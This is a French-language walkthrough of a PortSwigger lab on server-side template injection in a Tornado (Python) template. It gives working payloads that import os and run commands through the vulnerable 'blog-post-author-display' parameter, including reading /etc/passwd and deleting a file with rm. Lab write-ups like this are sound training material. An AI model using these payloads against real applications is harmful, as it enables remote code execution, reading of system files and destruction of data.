---
icon: brackets-curly
---

# SSTI basique en contexte de code (Python )

### Basic server-side template injection (code context)

{% embed url="https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic-code-context" %}

Ce laboratoire présente une vulnérabilité **Server-Side Template Injection (SSTI)** due à l'utilisation non sécurisée d’un **template Tornado**.\
L’objectif est d’exécuter du code arbitraire via le moteur de templates, puis de supprimer le fichier `morale.txt` situé dans le répertoire personnel de Carlos.

Un compte de test est fourni : **wiener : peter**.

#### **Analyse de l’application**

Dans la section permettant de définir la manière dont l’utilisateur souhaite être affiché lors d’un commentaire, il est possible de modifier le paramètre transmis :

<figure><img src="../../.gitbook/assets/image (285).png" alt="" width="563"><figcaption></figcaption></figure>

L’erreur retournée par le serveur confirme la présence d’un moteur **Python/Tornado**, ce qui laisse supposer une injection de template.

```bash
blog-post-author-display=user.JAAJAJAJ&csrf=mrMPde6YeaY1AVSQZizKC9IKWI3VFNoj
```

<figure><img src="../../.gitbook/assets/image (286).png" alt="" width="551"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (287).png" alt=""><figcaption></figcaption></figure>

{% embed url="https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Python.md#tornado---basic-injection" %}

#### **Tests d'injection basique**

Pour vérifier si le template est interprété :

```python
{{7*7}}
}}{{7*7
```

Le rendu confirme l’injection : le calcul est exécuté par le moteur de template.

<figure><img src="../../.gitbook/assets/image (288).png" alt=""><figcaption></figcaption></figure>

#### **Exécution de commandes**

Tornado permet l’import de modules directement dans le template

```python
{{os.system('whoami')}}
{%import os%}{{os.system('whoami')}}
```

#### **Lecture du fichier `/etc/passwd`**

Injection adaptée au paramètre vulnérable

{% code overflow="wrap" %}
```python
blog-post-author-display=user.name}}{%import os%}{{os.system('cat /etc/passwd')}&csrf=mrMPde6YeaY1AVSQZizKC9IKWI3VFNoj
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (289).png" alt=""><figcaption></figcaption></figure>

#### **Suppression du fichier morale.txt**

Commande finale pour valider le laboratoire :

{% code overflow="wrap" %}
```bash
blog-post-author-display=user.name}}{%import os%}{{os.system('rm /home/carlos/morale.txt')}&csrf=mrMPde6YeaY1AVSQZizKC9IKWI3VFNoj
```
{% endcode %}
